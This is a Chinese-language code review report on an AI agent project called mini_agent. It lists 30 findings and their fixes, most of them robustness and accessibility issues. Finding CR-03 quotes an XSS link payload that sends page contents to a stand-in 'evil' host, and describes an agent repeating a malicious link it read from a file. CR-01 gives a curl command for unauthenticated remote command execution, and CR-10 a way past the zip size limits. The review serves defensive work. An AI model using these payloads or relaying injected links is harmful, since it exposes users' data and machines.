# mini_agent 代码走查报告

> 范围：后端核心（core.py / llm.py / tools.py / skills.py / groups.py）、前端（app.js / index.html / app.css）、web 层与入口（web.py / web_server.py / cli.py / config.py / run_web.py）、tests/。
> 方式：只读走查（未改任何业务代码）。每条附 file:line，按 P0 / P1 / P2 分级。
> 来源：米开（后端核心）、米设（前端）、米测（web 层 + 测试）、Chief（交叉核验）。

## 概览

- **总计 30 条**：P0 **0** · P1 **4** · P2 **23** · 整洁度 **3**。
- **已复现 / 已验证**：CR-02（readread）、CR-15（IndexError）、CR-16（ValueError）——均已用临时脚本/命令复现。
- **待验证**：CR-08（levels 空事件对前端的影响）、CR-10（zipfile 是否重校验 file_size）、CR-12（依赖编辑是否真触发）——未构造端到端复现，如实标注。

---

## P0（严重）

无。三人均未发现数据丢失、越权读写用户密钥、或常见路径崩溃级别的缺陷。

---

## P1（应修）

### CR-01 · 非回环绑定 = 无鉴权的网络可达 RCE
- **严重度**：P1
- **位置**：`run_web.py:36`（`MINI_AGENT_HOST`）、`mini_agent/web_server.py:50`（`--host`）、`mini_agent/web.py:832`（do_POST 唯一防护是 `X-Mini-Agent: 1` 头）、`mini_agent/web.py:1009`（`approveShell` 由请求体客户端控制）、`mini_agent/tools.py`（bash 工具任意命令执行）
- **问题**：服务端没有任何鉴权，唯一的「CSRF」是一个自定义请求头，只能挡浏览器跨域、挡不住非浏览器客户端（curl/脚本可随意伪造）。`--host 0.0.0.0` 或 `MINI_AGENT_HOST=0.0.0.0` 一开，局域网任意主机即可让 agent 以用户身份读/写/执行。
- **触发**：`MINI_AGENT_HOST=0.0.0.0 python run_web.py`，然后 `curl -H 'X-Mini-Agent: 1' -d '{"session":"…","prompt":"运行 bash …","approveShell":false}' http://host:8765/api/chat`。
- **建议**：检测到非 loopback 地址时拒绝启动，或强制要求鉴权 token（启动时打印、页面带上）；至少强警告。
- **来源**：米测、Chief

### CR-02 · `llm.py` tool_call 的 `name` 用 `+=` 累积，网关每 chunk 重发 name 会拼成 `readread`（已复现）
- **严重度**：P1
- **位置**：`mini_agent/llm.py:188`（`slot["name"] += fn["name"]`）
- **问题**：`arguments`（L190）确实该累加，但 `name` 不该。OpenAI 官方只在首个 chunk 发一次 name，但不少网关（Azure / one-api / Ollama 桥接等）会在每个 tool_calls delta 重发完整 name。
- **复现**：临时 fake server 让 name 重发两次 → 重组出 `'readread'`，`_execute_tool` 查无此工具 → 工具静默失败（模型以为调了工具，实际没执行）。
- **建议**：`if fn.get("name") and not slot["name"]: slot["name"] = fn["name"]`（或直接覆盖）。
- **来源**：米开（已复现）

### CR-03 · XSS：markdown 链接 `href` 未做协议白名单
- **严重度**：P1
- **位置**：`mini_agent/web/app.js:21`（`inline()` 内 `\[([^\]]+)\]\(([^)\s]+)\)` → `'<a href="$2" …>'`）
- **问题**：捕获的 URL 原样塞进 `href`，不校验 scheme。`javascript:`/`data:` 这类 scheme 不含 `&<>"`，`esc()` 不会转义，会原样落到 `href`。
- **触发**：让 agent 读一个含 `[点我](javascript:fetch('//evil')?q=document.body.innerText)` 的文件，模型复述该链接 → 用户点击即在页面 origin 执行脚本，可读走 DOM 里的聊天/工具输出（含敏感文件内容）。
- **建议**：渲染前只放行 `http://`、`https://`、`mailto:`，其它按纯文本输出。
- **来源**：米设、Chief

### CR-04 · `openGroup` / `openSession` 无错误处理，失败时静默空白 + 未处理 Promise rejection
- **严重度**：P1
- **位置**：`mini_agent/web/app.js:525`（openSession 的 `await api("/api/session?id=…")`）、`app.js:1447`（openGroup 的 `await api("/api/groups/get?id=…")`）
- **问题**：两处 `await api(...)` 均无 try/catch。此时 `chat` 已被清空、`state.mode`/成员条已切换。
- **触发**：群在另一标签页被删 / 网络抖动 → `api()` 抛错 → 未捕获 rejection，用户看到空白群聊视图、无任何提示；`openSession` 在 `renderSessions.onclick` 与 `deleteSession` 的调用同样没兜底。
- **建议**：包 try/catch，失败时 `note(错误)` 并回退到最近会话。
- **来源**：米设

---

## P2（小问题 / 健壮性）

### CR-05 · LLM 请求超时固定 600s、不可配置
- **位置**：`mini_agent/llm.py:144`、`llm.py:246`（`timeout=config.get("timeout") or 600`）
- **问题**：正常 agent 路径里 `model` 配置从不带 `timeout`，实际永远是 600s。连接挂起时一个回合卡满 10 分钟（只能靠 abort）。`list_models` 已把超时钳到 10s，主 chat 路径却没有。
- **建议**：settings 增加超时字段，或给更短默认。
- **来源**：米开

### CR-06 · 回退 tool_call id 用 `hash()`（进程级盐化 + 碰撞）
- **位置**：`mini_agent/llm.py:204`（`f"call_{idx}_{abs(hash(slot['name'])) % 100000}"`）
- **问题**：字符串 `hash` 带 PYTHONHASHSEED，跨进程非确定，且有 1/100000 碰撞；虽只是无 id 时兜底、单进程内一致，但既不稳又不唯一。
- **建议**：改自增计数器或 `uuid4`。
- **来源**：米开

### CR-07 · `summarized` 用字符串前缀当控制信号，脆弱
- **位置**：`mini_agent/core.py:284`（`summarized = not summary.startswith(_HEADER_FOLDED)`）
- **问题**：`_summarize` 靠「成功返回 `_HEADER_SUMMARY+…`、失败返回 `_HEADER_FOLDED`」区分，调用方反推。若重命名常量、或摘要正文恰好以该前缀开头，标志静默翻转。
- **建议**：`_summarize` 返回 `(text, ok)` 二元组。
- **来源**：米开

### CR-08 · 单条超大 turn 时 `_compress_context` 发 `levels: []` 的压缩事件（待验证）
- **位置**：`mini_agent/core.py:275-310`（`_compress_context` 的 levels 累积与事件返回）
- **问题**：当最新一轮本身超 L0 预算，`_align_back` 把 `cut0` 退到 1，L1/L2 区为空，只有 `_truncate_largest` 兜底截一条。此时事件 `levels=[]`、`freed>0`——契约说 levels 是 {1,2} 子集，空数组对前端「按 levels 拼文案」是否友好待验证。
- **建议**：levels 为空时补标记，或明确前端容忍。
- **来源**：米开（待验证）

### CR-09 · `Agent.reset()` 是死代码，且与 `run()` 并发会列表竞态
- **位置**：`mini_agent/core.py:325-329`（`reset()` 里 `del self.messages[1:]` 无锁）
- **问题**：Python 侧无任何调用方（只有前端 `view.reset()` 是另一回事）。若在 `run()` 运行期间调 `reset()`，会与 `run()` 的 `messages.append` 竞争。
- **建议**：删除，或加锁/文档化「禁止运行中调用」。
- **来源**：米开

### CR-10 · 大小上限只信头部声明的 `ZipInfo.file_size`（待验证）
- **位置**：`mini_agent/skills.py:347`（`total = sum(i.file_size …)`）、`skills.py:350`（`any(i.file_size > MAX_FILE_SIZE …)`）、`skills.py:324`（`copyfileobj` 按实际解压字节写盘、无累计上限）
- **问题**：校验用头部声明的解压后大小，而 `_safe_extract` 按实际流出字节写盘。伪造中央目录让 `file_size` 写小、实际 deflate 流出大量数据，即可绕过 5MB/单文件、20MB/总上限。威胁面是 loopback + 自上传，故 P2。
- **建议**：`copyfileobj` 里跑「已写字节数」计数器，超限即断并清理。（zipfile 是否在读取时重校验待验证）
- **来源**：米开（待验证）

### CR-11 · `GroupSession.start()` 不自查去重 mentions，依赖路由先 dedupe
- **位置**：`mini_agent/groups.py:338`（`queue = [(m, prompt, True) for m in mentions]`）
- **问题**：`queued` 是 set（去重），但 `queue` 直接展开 mentions。路由 `_group_chat` 已去重，但 `start()` 作为领域层公开方法被直接调用且传 `[A, A]` 时，A 会在同一轮跑两次。
- **建议**：`start()` 入口 `mentions = dedupe(mentions)` 自保。
- **来源**：米开

### CR-12 · `edit` 描述与实现语义不符（待验证）
- **位置**：`mini_agent/tools.py:185`（描述「all edits … applied against the original content」）
- **问题**：`_edit` 循环是 `current = current[:first] + new + current[first+len(old):]`，即**顺序应用**（每个 edit 看到的是前一个 edit 改后的结果）。不重叠编辑二者等价；但「edit1 的 newText 含 edit2 的 oldText」这类依赖编辑时，行为与文档相反。
- **建议**：改描述，或改成「先全部定位、再统一替换」。
- **来源**：米开（待验证）

### CR-13 · `_body` 对 `int(Content-Length)` 无保护、`read(length)` 无上限
- **位置**：`mini_agent/web.py:718`
- **问题**：非数字 `Content-Length` → `ValueError` 未捕获 → 该 handler 线程 traceback、客户端连接被 reset（无 JSON 400）；超大 Content-Length + 慢速发送 = 慢速占用线程。
- **建议**：`try: length=int(…); except ValueError: 400`，并给 `read` 设上限。
- **来源**：米测、Chief

### CR-14 · `_known_workspaces()` 迭代 `_sessions` 没拿锁
- **位置**：`mini_agent/web.py:1223`（`[s.info() for s in _sessions.values()] + list(_disk_meta.values())`）
- **问题**：`_state_payload`（web.py:1233）拿了 `_sessions_lock`，但 `_known_workspaces` 在 `_state_payload` 的 `with` 块之外被调用（web.py:1244），迭代 `_sessions.values()` 时若另一线程 `_new_session`/`_delete_session` 改字典 → `RuntimeError: dictionary changed size during iteration`。
- **触发**：`/api/state` 请求与新建/删除会话并发。
- **建议**：在 `_known_workspaces` 内用 `with _sessions_lock` 包住迭代。
- **来源**：Chief（定级 P2）

### CR-15 · 入口参数缺值 → IndexError（已验证）
- **位置**：`mini_agent/cli.py:67-70`、`mini_agent/web_server.py:41-46`（`take()` 里 `args[i+1]`）
- **问题**：`--cwd`/`--port`/`--host` 作为最后一个参数时越界。
- **复现**：`python -m mini_agent --cwd` → `IndexError: list index out of range`（cli.py:69）；`python -m mini_agent.web_server --port` → `IndexError`（web_server.py:44）。
- **建议**：`take()` 里先判 `i+1 >= len(args)`。
- **来源**：米测（已验证）

### CR-16 · 非法 env 值启动崩溃（已验证）
- **位置**：`mini_agent/config.py:22-23`（`float(env["LLM_TEMPERATURE"])` / `int(env["LLM_MAX_TOKENS"])`）
- **问题**：非法值抛 ValueError/TypeError，无友好提示。
- **复现**：`LLM_TEMPERATURE=abc python -c "from mini_agent.config import model_config"` → `ValueError: could not convert string to float: 'abc'`。
- **建议**：try/except 忽略非法值回退 None。
- **来源**：米测（已验证）

### CR-17 · `_windows_picker_script` 读 `.ps1` 无 try/except
- **位置**：`mini_agent/web.py:1106`
- **问题**：`pick_folder.ps1` 缺失时 `open()` 抛 `FileNotFoundError`（OSError），而 `/api/workspace/pick` 只 `except RuntimeError` → 500 无 body。
- **建议**：包成 RuntimeError 或捕获 OSError。
- **来源**：米测

### CR-18 · `subprocess.run` 无 timeout（对话框挂起永久占锁）
- **位置**：`mini_agent/web.py:1137`（osascript）、`web.py:1157`（powershell）、`web.py:1177`（zenity/kdialog）
- **问题**：对话框被用户一直挂着时，handler 线程永久阻塞并持有 `_pick_lock`，此后 `/api/workspace/pick` 永远 409。
- **建议**：加 timeout（取消即回 ""）。
- **来源**：米测

### CR-19 · `inline()` 顺序替换导致 code 内 markdown 被二次解析
- **位置**：`mini_agent/web/app.js:16-21`（code 替换在 strong/em/link 之前）
- **问题**：`` `**x**` `` 先变 `<code>**x**</code>`，再被 `**` 规则解析成 `<code><strong>x</strong></code>`（行内代码不再是字面量，链接同理）。
- **建议**：先抽 code 占位符、替换完再回填。
- **来源**：米设

### CR-20 · `mentionMember` 用 `split(token).join("")` 切换，bot 名互为子串时破坏文本
- **位置**：`mini_agent/web/app.js:1406-1410`
- **问题**：存在 bot「米」与「米设」时，输入「@米设」点「米」chip → `"@米设".split("@米").join("")` = `"设"`。
- **建议**：按 token 边界（前/后空白或标点）精确匹配替换。
- **来源**：米设

### CR-21 · thinking / 工具卡片折叠头缺 `aria-expanded`
- **位置**：`mini_agent/web/app.js:230`（thinking head onclick）、`app.js:276`（tool head onclick）
- **问题**：展开态只靠 `.open` class，head 是 button 却无 `aria-expanded`。
- **建议**：toggle 时同步 `head.setAttribute("aria-expanded", …)`。
- **来源**：米设

### CR-22 · 多处 `×` 删除按钮只有 `title` 无 `aria-label`
- **位置**：`mini_agent/web/app.js:401`（session-del）、`app.js:1264`（group-del）、`app.js:1582`（bot-del）
- **问题**：可访问名是「乘号」而非「删除 XX」；`skill-del`（app.js:1102）已有 `aria-label`，不一致。
- **建议**：统一补 `aria-label`。
- **来源**：米设

### CR-23 · `switchWorkspace` 未关闭群聊流与群审批轮询
- **位置**：`mini_agent/web/app.js:459-464`（只 `closeStream()`）
- **问题**：群模式下切 workspace 时 `groupSource`/`groupPollTimer` 要等 `openSession` 才清；若 `/api/workspace` 失败走 catch 则不清，残留轮询。
- **建议**：对称补 `closeGroupStream()` + `stopGroupApprovalPolling()`。
- **来源**：米设

### CR-24 · `sendBtn` 无 `aria-label`
- **位置**：`mini_agent/web/app.js:585-588`
- **问题**：靠 `textContent` 显示 `↑`/`■`，可访问名无语义。
- **建议**：同步设置 `aria-label`（"发送"/"停止"）。
- **来源**：米设

### CR-25 · `@` 补全面板非语义 listbox
- **位置**：`mini_agent/web/app.js:1704`、`mini_agent/web/index.html:89`
- **问题**：面板是 `<div>`，键盘导航靠 input keydown 而非 focus 管理，无 `role="listbox"`/`aria-activedescendant`。
- **建议**：面板 `role="listbox"`、候选项 `role="option"` + `aria-selected`。
- **来源**：米设

### CR-26 · 入口文件 / 入口参数无测试覆盖
- **位置**：`run_web.py`（整文件无测试）、`mini_agent/web_server.py:36-68`（main）、`mini_agent/cli.py:61-89`（main）、`mini_agent/config.py:16-23`（model_config）
- **问题**：现有测试只直接调 `web_server.serve()`；`_env_port` 非法值回退、端口占用分支（run_web.py:43-46）、`--port/--host/--cwd` 解析、`model_config` 的 env 解析（含 CR-15/CR-16 的越界与非法值）、`webbrowser.open` 异常吞掉均无断言。旧用例只覆盖 `__main__.py` 无 key 报错。
- **建议**：补入口参数与 env 解析的单元测试。
- **来源**：米测

### CR-27 · `_pick_folder` Linux 分支、`_body` 异常、`pick_folder.ps1` 逻辑无测试
- **位置**：`mini_agent/web.py:1174-1181`（zenity/kdialog 分支）、`mini_agent/web.py:717-725`（`_body`）、`mini_agent/web/pick_folder.ps1`
- **问题**：Linux 文件夹选择器分支、非 JSON body / 非数字 Content-Length、以及 IFileOpenDialog 的实际行为（FOS_PICKFOLDERS/COM 释放/取消路径）均未覆盖；现有断言只检查脚本字符串含 `ToBase64String`/`GetBytes($d.SelectedPath)`/`$o.TopMost = $true`，不验证逻辑本身。
- **建议**：补对应用例（喂 Linux 分支 + `_body` 异常 + ps1 的字符串/结构断言）。
- **来源**：米测

---

## 整洁度 / 可读性 / 效率

### CR-28 · `_Approval`（web）与 `Approval`（groups）重复定义
- **位置**：`mini_agent/web.py:305` 与 `mini_agent/groups.py:40`
- **问题**：两个 5 行同构的类，因「groups 反向 import web 会循环」而复制了一份。属可接受的取舍，但值得抽到一个共享模块（如 `mini_agent/approval.py`）消除重复。
- **建议**：抽共享模块。
- **来源**：米测

### CR-29 · `do_GET` / `do_POST` 过长
- **位置**：`mini_agent/web.py:733-828`（do_GET，~95 行）、`web.py:831-994`（do_POST，~160 行）
- **问题**：路由全部堆在两个方法里，可读性差。可用「路径 → 处理器」映射表（如 `ROUTES = {"/api/chat": self._chat, …}`）分发，或至少抽成若干私有方法。
- **建议**：路由表化。
- **来源**：米测

### CR-30 · `config.model_config` 与 `web._model_from` 重复构建 model 字典
- **位置**：`mini_agent/config.py:16-23` 与 `mini_agent/web.py:115`
- **问题**：两处各自从配置取 `base_url/api_key/model/temperature/max_tokens`，字段集有微妙差异，易漂移。
- **建议**：统一成一个 `model_from(config)`。
- **来源**：米测

> 另：`core.reset()` 死代码（CR-09）、`tools.edit` 描述与实现不符（CR-12）、`llm.py` 用 `hash()` 造 id（CR-06）同属整洁度范畴，已在上文 P2 列出，不重复。

---

## 建议优先修（Top 5）

1. **CR-03**（markdown `javascript:` XSS）——前端可直接触达的安全洞，改一行白名单即可。
2. **CR-02**（tool_call `name +=`）——已复现，会导致工具静默失败，影响面广（所有非 OpenAI 网关）。
3. **CR-01**（非回环绑定无鉴权）——把「本地工具」暴露成网络 RCE 的 footgun，需拒绝非 loopback 或加 token。
4. **CR-04**（openGroup/openSession 无兜底）——常见路径的空白界面 + 未处理 rejection，用户体验受损。
5. **CR-13 / CR-14**（`_body` 输入校验 + `_known_workspaces` 锁）——两个低成本、确定性较高的健壮性修复。

## 复现状态

| 状态 | 条目 |
|---|---|
| 已复现/已验证 | CR-02（readread）、CR-15（IndexError）、CR-16（ValueError） |
| 待验证（已随修复轮解决） | CR-08（levels 空 → 已修+补测）、CR-10（zip 实际字节 → 已修+补测）、CR-12（依赖编辑 → 已改描述） |
| 静态读码结论（未复现） | 其余全部 |

---

## 修复状态（修复轮）

> 修复轮分工：米开（后端/web/入口 19 条）、米设（前端 9 条）、米测（补回归测试，覆盖 CR-26/27 测试盲点）。**30 条全部已修，无待修。**

| CR | 修复人 | 状态 | 回归测试 |
|---|---|---|---|
| CR-01 | 米开 | 已修（`web_server._is_loopback` 拒绝非回环） | `test_fixes.test_non_loopback_host_refused` |
| CR-02 | 米开 | 已修（`name` 只赋值一次，args 仍累加） | `test_fixes.test_tool_call_name_not_duplicated_across_chunks` |
| CR-03 | 米设 | 已修（markdown 链接 scheme 白名单） | 无前端自动化（见文末说明） |
| CR-04 | 米设 | 已修（openGroup/openSession try/catch 兜底） | 无前端自动化 |
| CR-05 | 米开 | 已修（`DEFAULT_REQUEST_TIMEOUT=300`） | `test_fixes.test_default_request_timeout` |
| CR-06 | 米开 | 已修（兜底 id 用 `uuid4`） | `test_fixes.test_fallback_tool_call_id_is_uuid_hex_and_unique` |
| CR-07 | 米开 | 已修（`_summarize` 返回 `(text, ok)`） | 既有 `test_context_compression` L2 摘要用例 |
| CR-08 | 米开 | 已修（兜底截断补 `levels.append(1)`） | `test_fixes.test_fallback_truncate_levels_not_empty` |
| CR-09 | 米开 | 已修（删 `Agent.reset()`） | 既有全量回归 |
| CR-10 | 米开 | 已修（`_safe_extract` 按实际解压字节计数） | `test_fixes.test_safe_extract_counts_actual_bytes` |
| CR-11 | 米开 | 已修（`start()` 入口 `dict.fromkeys` 去重） | `test_fixes.test_start_dedupes_mentions` |
| CR-12 | 米开 | 已修（edit 描述改为「顺序应用」） | 无（纯文档/描述） |
| CR-13 | 米开 | 已修（`_body` 校验 Content-Length + 16MB 上限） | `test_fixes.test_non_numeric_content_length_is_400` / `test_oversized_content_length_is_413` |
| CR-14 | 米开 | 已修（`_known_workspaces` 迭代拿 `_sessions_lock`） | 既有 `/api/state` 用例（竞态难确定性测） |
| CR-15 | 米开 | 已修（缺值 → `SystemExit` 友好消息） | `test_fixes.test_missing_arg_value_is_clean_exit` |
| CR-16 | 米开 | 已修（`_opt_float`/`_opt_int` 非法值回退 None） | `test_fixes.test_model_config_tolerates_bad_env` |
| CR-17 | 米开 | 已修（`.ps1` 缺失 OSError → RuntimeError） | `test_fixes.test_missing_picker_script_is_runtimeerror` |
| CR-18 | 米开 | 已修（`subprocess.run` 加 `PICKER_TIMEOUT`，超时 → ""） | `test_fixes.test_picker_timeout_treated_as_cancel` |
| CR-19~25 | 米设 | 已修（前端 inline 二次解析/mentionMember/aria/sendBtn/switchWorkspace/补全面板等） | 无前端自动化 |
| CR-26 | 米测 | 已补测（入口参数/env 解析） | `test_fixes`（`EntryPointFixTest`） |
| CR-27 | 米测 | 已补测（Linux picker 分支 / `_body` 异常） | `test_fixes`（`PickerFixTest` / `BodyValidationTest`） |
| CR-28 | 米开 | 已修（新建 `approval.py`，web/groups 共用） | 既有 `test_web` / `test_groups` 审批用例 |
| CR-29 | 米开 | 已修（do_GET/do_POST 路由分发表 + 私有方法） | 既有 `test_web` 全路由 |
| CR-30 | 米开 | 已修（`config.model_from` 共享） | `test_fixes.test_model_config_*` |

> 前端（CR-03/04/19-25）无前端测试框架，未加自动化用例（按要求不做假测试），以 `node --check` 通过 + 人工金路径冒烟留证（米设侧）。

### 修复后全量结果（7 套）
`test_mini_agent` 31 · `test_web` 28 · `test_skills` 52 · `test_context_compression` 24 · `test_models` 14 · `test_groups` 32 · `test_fixes` 16 = **197 项全绿**。
